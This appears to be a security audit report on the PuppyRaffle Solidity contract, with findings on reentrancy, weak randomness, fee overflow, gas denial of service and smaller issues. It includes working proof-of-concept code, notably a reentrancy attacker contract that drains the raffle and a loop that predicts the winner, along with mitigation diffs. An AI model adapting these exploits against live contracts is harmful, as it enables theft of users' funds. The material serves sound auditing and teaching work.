# PuppyRaffle Audit Findings

- Scope: `src/PuppyRaffle.sol` (commit 2a47715b30cf11ca82db148704e67652ad679cd8)
- Solidity 0.7.6, Ethereum

| Severity | Count |
|---|---|
| High | 4 |
| Medium | 2 |
| Low | 2 |
| Info | 5 |
| Gas | 2 |

| ID | Title |
|---|---|
| H-1 | Reentrancy in `refund` drains all entrance fees |
| H-2 | Weak randomness in `selectWinner` (winner and rarity) |
| H-3 | Overflow and unsafe cast of `totalFees` lock fees |
| H-4 | Refunded slots still counted in `selectWinner` |
| M-1 | Quadratic duplicate check in `enterRaffle` (gas DoS) |
| M-2 | Strict balance check in `withdrawFees` can lock fees |
| L-1 | `getActivePlayerIndex` returns 0 for index 0 and non-players |
| L-2 | Missing zero-address checks for `feeAddress` |
| I-1 ~ I-5 | Floating pragma, old version, dead code, magic numbers, missing events |
| G-1 ~ G-2 | constant/immutable, storage length in loops |

### [H-1] Reentrancy in `PuppyRaffle::refund` allows an attacker to drain all entrance fees

**Description:** `refund` sends ETH to the caller before it removes them from the `players` array.
This breaks the Checks-Effects-Interactions (CEI) pattern. `sendValue` uses a low-level `call`,
so if the player is a contract, its `receive` function runs before the state is updated and can
call `refund` again with the same `playerIndex`.

```solidity
function refund(uint256 playerIndex) public {
    address playerAddress = players[playerIndex];
    require(playerAddress == msg.sender, "PuppyRaffle: Only the player can refund");
    require(playerAddress != address(0), "PuppyRaffle: Player already refunded, or is not active");

@>  payable(msg.sender).sendValue(entranceFee);
@>  players[playerIndex] = address(0);
    emit RaffleRefunded(playerAddress);
}
```

**Impact:** An attacker who pays the entrance fee once can repeatedly refund it and steal
every other player's entrance fee, leaving the raffle with zero balance.

**Proof of Concept:**
1. Four players enter the raffle (4 ETH in the contract).
2. The attacker contract enters with 1 ETH and calls `refund`.
3. Its `receive` function calls `refund` again while the contract still has funds.
4. The raffle balance goes to 0 and the attacker contract ends with 5 ETH.

Add the following to `test/PuppyRaffleTest.t.sol` and run `forge test --mt testReentrancyRefund`.

```solidity
function testReentrancyRefund() public {
    address[] memory players = new address[](4);
    players[0] = playerOne;
    players[1] = playerTwo;
    players[2] = playerThree;
    players[3] = playerFour;
    puppyRaffle.enterRaffle{value: entranceFee * 4}(players);

    ReentrancyAttacker attacker = new ReentrancyAttacker(puppyRaffle);
    address attackUser = makeAddr("attackUser");
    vm.deal(attackUser, 1 ether);

    uint256 startingRaffleBalance = address(puppyRaffle).balance;
    uint256 startingAttackerBalance = address(attacker).balance;

    vm.prank(attackUser);
    attacker.attack{value: entranceFee}();

    assertEq(address(puppyRaffle).balance, 0);
    assertEq(address(attacker).balance, startingAttackerBalance + startingRaffleBalance + entranceFee);
}

contract ReentrancyAttacker {
    PuppyRaffle puppyRaffle;
    uint256 entranceFee;
    uint256 attackerIndex;

    constructor(PuppyRaffle _puppyRaffle) {
        puppyRaffle = _puppyRaffle;
        entranceFee = puppyRaffle.entranceFee();
    }

    function attack() external payable {
        address[] memory players = new address[](1);
        players[0] = address(this);
        puppyRaffle.enterRaffle{value: entranceFee}(players);
        attackerIndex = puppyRaffle.getActivePlayerIndex(address(this));
        puppyRaffle.refund(attackerIndex);
    }

    receive() external payable {
        if (address(puppyRaffle).balance >= entranceFee) {
            puppyRaffle.refund(attackerIndex);
        }
    }
}
```

**Recommended Mitigation:** Update the state and emit the event before sending ETH.
The refund still goes to `msg.sender`, so clearing the array slot first does not lose the address.

```diff
     require(playerAddress != address(0), "PuppyRaffle: Player already refunded, or is not active");

-    payable(msg.sender).sendValue(entranceFee);
-
     players[playerIndex] = address(0);
     emit RaffleRefunded(playerAddress);
+    payable(msg.sender).sendValue(entranceFee);
 }
```

### [H-2] Weak randomness in `PuppyRaffle::selectWinner` lets users predict or influence the winner and the puppy's rarity

**Description:** The winner index and the rarity are derived from on-chain values.
`msg.sender` is chosen by the caller, and `block.timestamp` and `block.difficulty` are known
before the call (and can be influenced by validators). Anyone can compute the result in advance
and call `selectWinner` only when they win.

```solidity
@>  uint256 winnerIndex =
@>      uint256(keccak256(abi.encodePacked(msg.sender, block.timestamp, block.difficulty))) % players.length;
    ...
@>  uint256 rarity = uint256(keccak256(abi.encodePacked(msg.sender, block.difficulty))) % 100;
```

**Impact:** The raffle is not random. An attacker can guarantee that they win the entire prize pool
and choose the rarest (legendary) puppy, so honest players have no real chance of winning.

**Proof of Concept:**
1. Four players enter, and the raffle duration passes.
2. The attacker computes the same hash as `selectWinner` for upcoming timestamps until the result is their own index.
3. At that timestamp, the attacker calls `selectWinner` and becomes `previousWinner`.

On a real chain, an attacker contract can run the same calculation in each block and only call
`selectWinner` when the result is favorable.

Run `forge test --mt testWeakRandomness`.

```solidity
function testWeakRandomness() public playersEntered {
    address attacker = playerTwo; // index 1
    vm.warp(block.timestamp + duration + 1);
    vm.roll(block.number + 1);

    uint256 t = block.timestamp;
    while (true) {
        uint256 predicted = uint256(keccak256(abi.encodePacked(attacker, t, block.difficulty))) % 4;
        if (predicted == 1) break;
        t++;
    }

    vm.warp(t);
    vm.prank(attacker);
    puppyRaffle.selectWinner();

    assertEq(puppyRaffle.previousWinner(), attacker);
}
```

**Recommended Mitigation:** Use a cryptographically provable random number generator such as
Chainlink VRF: request randomness in one transaction and select the winner in the callback.

### [H-3] Overflow and unsafe cast of `PuppyRaffle::totalFees` lose fees and permanently lock them

**Description:** `totalFees` is a `uint64`, and the contract uses Solidity 0.7.6, which has no
built-in overflow checks. The fee is also cast down with `uint64(fee)`, which silently drops
the higher bits. The maximum `uint64` value is about 18.4 ETH, so with a 1 ETH entrance fee
the accumulated fees overflow after roughly 93 players.

```solidity
    uint256 totalAmountCollected = players.length * entranceFee;
    uint256 prizePool = (totalAmountCollected * 80) / 100;
    uint256 fee = (totalAmountCollected * 20) / 100;
@>  totalFees = totalFees + uint64(fee);
```

**Impact:** `totalFees` becomes smaller than the fees actually collected. Because `withdrawFees`
requires `address(this).balance == uint256(totalFees)`, the check can never pass again, so all
collected fees are permanently locked in the contract.

**Proof of Concept:**
1. Four players enter and a winner is selected. `totalFees` is 0.8 ETH.
2. Eighty-nine players enter and a winner is selected. The real total should be 18.6 ETH.
3. `totalFees` wraps around to ~0.153 ETH, which is less than before.
4. `withdrawFees` reverts because the balance no longer matches `totalFees`.

Run `forge test --mt testTotalFeesOverflow`.

```solidity
function testTotalFeesOverflow() public playersEntered {
    vm.warp(block.timestamp + duration + 1);
    vm.roll(block.number + 1);
    puppyRaffle.selectWinner();
    uint256 startingTotalFees = puppyRaffle.totalFees();

    uint256 n = 89;
    address[] memory players = new address[](n);
    for (uint256 i = 0; i < n; i++) {
        players[i] = address(i + 5000);
    }
    puppyRaffle.enterRaffle{value: entranceFee * n}(players);

    vm.warp(block.timestamp + duration + 1);
    vm.roll(block.number + 1);
    puppyRaffle.selectWinner();

    uint256 endingTotalFees = puppyRaffle.totalFees();
    assertTrue(startingTotalFees > endingTotalFees);

    vm.expectRevert("PuppyRaffle: There are currently players active!");
    puppyRaffle.withdrawFees();
}
```

**Recommended Mitigation:** Use Solidity 0.8 or later (checked arithmetic), store `totalFees` as
`uint256`, and remove the unsafe cast.

```diff
-    uint64 public totalFees = 0;
+    uint256 public totalFees = 0;
 ...
-    totalFees = totalFees + uint64(fee);
+    totalFees = totalFees + fee;
```

### [H-4] Refunded slots are still counted in `PuppyRaffle::selectWinner`, so payouts use fees that belong to the protocol or the raffle gets stuck

**Description:** `refund` sets the slot to `address(0)` but keeps it in `players`, so `players.length`
still counts refunded players. `selectWinner` computes the prize and fee from `players.length`,
which includes entrance fees that were already refunded.

```solidity
@>  uint256 totalAmountCollected = players.length * entranceFee;
    uint256 prizePool = (totalAmountCollected * 80) / 100;
    uint256 fee = (totalAmountCollected * 20) / 100;
```

**Impact:** No attacker is needed: a normal refund by any player triggers it.
- If the contract holds fees from earlier rounds, the oversized prize is paid out of those fees,
  so protocol fees go to the winner, and `totalFees` no longer matches the balance, which locks
  `withdrawFees` (see M-2).
- If the contract does not hold enough ETH, the payout reverts and the raffle cannot be completed.
- The winner can also be `address(0)`, in which case `_safeMint` reverts.

**Recommended Mitigation:** Track the funds and active players of the current raffle explicitly
(for example `totalAmountCollected += msg.value` on enter and `-= entranceFee` on refund),
or remove refunded players from the array instead of leaving `address(0)` slots.

### [M-1] Unbounded duplicate check in `PuppyRaffle::enterRaffle` causes a gas-based denial of service

**Description:** `enterRaffle` checks for duplicates by comparing every pair of players in the
`players` array. The number of comparisons grows quadratically (about n²/2), so each new entrant
pays more gas than the previous ones.

```solidity
@>  for (uint256 i = 0; i < players.length - 1; i++) {
@>      for (uint256 j = i + 1; j < players.length; j++) {
            require(players[i] != players[j], "PuppyRaffle: Duplicate player");
        }
    }
```

**Impact:** Later entrants pay far more gas for the same entrance fee. In our test, the first
100 players used ~6.56M gas while the next 100 used ~19.24M gas (about 2.9x). An attacker can
enter many addresses early to make entering too expensive for others, and if the array grows
large enough, entering can exceed the block gas limit so no one can join.

**Proof of Concept:**
1. Enter 100 players and measure the gas used.
2. Enter another 100 players with different addresses and measure again.
3. The second group costs about 2.9x more gas.

Run `forge test --mt testDenialOfService -vv`.

```solidity
function testDenialOfService() public {
    uint256 n = 100;

    address[] memory first = new address[](n);
    for (uint256 i = 0; i < n; i++) {
        first[i] = address(i + 1000);
    }
    uint256 gasStart = gasleft();
    puppyRaffle.enterRaffle{value: entranceFee * n}(first);
    uint256 gasFirst = gasStart - gasleft();

    address[] memory second = new address[](n);
    for (uint256 i = 0; i < n; i++) {
        second[i] = address(i + 2000);
    }
    gasStart = gasleft();
    puppyRaffle.enterRaffle{value: entranceFee * n}(second);
    uint256 gasSecond = gasStart - gasleft();

    emit log_named_uint("first 100", gasFirst);
    emit log_named_uint("second 100", gasSecond);
    assertTrue(gasFirst < gasSecond);
}
```

**Recommended Mitigation:** Track entrants with a mapping so each new player is checked in
constant time. Reset it per raffle with an id instead of clearing the mapping.
(Also consider whether the duplicate check is useful at all, since one user can create many addresses.)

```diff
+    mapping(address => uint256) public addressToRaffleId;
+    uint256 public raffleId = 1;

     function enterRaffle(address[] memory newPlayers) public payable {
         require(msg.value == entranceFee * newPlayers.length, "PuppyRaffle: Must send enough to enter raffle");
         for (uint256 i = 0; i < newPlayers.length; i++) {
+            require(addressToRaffleId[newPlayers[i]] != raffleId, "PuppyRaffle: Duplicate player");
+            addressToRaffleId[newPlayers[i]] = raffleId;
             players.push(newPlayers[i]);
         }
-
-        // Check for duplicates
-        for (uint256 i = 0; i < players.length - 1; i++) {
-            for (uint256 j = i + 1; j < players.length; j++) {
-                require(players[i] != players[j], "PuppyRaffle: Duplicate player");
-            }
-        }
         emit RaffleEnter(newPlayers);
     }

     function selectWinner() external {
+        raffleId = raffleId + 1;
         ...
```

### [M-2] Strict balance check in `PuppyRaffle::withdrawFees` can lock all fees

**Description:** `withdrawFees` only works when the contract balance is exactly equal to `totalFees`.

```solidity
@>  require(address(this).balance == uint256(totalFees), "PuppyRaffle: There are currently players active!");
```

**Impact:** Anyone can force ETH into the contract (for example with `selfdestruct`, which does not
call `receive`), and the overflow in H-3 also makes the values differ. In both cases the check can
never pass again and all fees are permanently locked.

**Recommended Mitigation:** Do not compare against the contract balance. Check the original intent
(no active players) directly and rely on internal accounting.

```diff
-    require(address(this).balance == uint256(totalFees), "PuppyRaffle: There are currently players active!");
+    require(players.length == 0, "PuppyRaffle: There are currently players active!");
```

### [L-1] `PuppyRaffle::getActivePlayerIndex` returns 0 both for the player at index 0 and for non-players

**Description:** The function returns `0` when the player is not found, but `0` is also a valid index.

**Impact:** The player at index 0 cannot tell whether they are active. They may try to enter again
(and fail on the duplicate check, wasting gas) or call `refund` with the wrong index.

**Recommended Mitigation:** Revert when the player is not found, or return `(bool found, uint256 index)`.

### [L-2] Missing zero-address checks for `feeAddress`
The constructor and `changeFeeAddress` accept `address(0)`, which would send fees to nowhere.

### [I-1] Floating pragma (`^0.7.6`)
Pin an exact compiler version so the audited code is the deployed code.

### [I-2] Outdated Solidity version
0.7.6 has no built-in overflow checks (see H-3). Use a recent 0.8.x version.

### [I-3] `_isActivePlayer` is never used
Dead code. Remove it to reduce deployment cost and confusion.

### [I-4] Magic numbers
Use named constants for `80`, `20`, and `100` (prize and fee percentages).

### [I-5] Missing events
`selectWinner` and `withdrawFees` change state and move funds without emitting events.

### [G-1] Unchanged state variables should be constant or immutable
`raffleDuration` should be `immutable`; `commonImageUri`, `rareImageUri`, `legendaryImageUri` should be `constant`.

### [G-2] Storage array length read in loops
`players.length` is read from storage on every iteration. Cache it in a local variable.
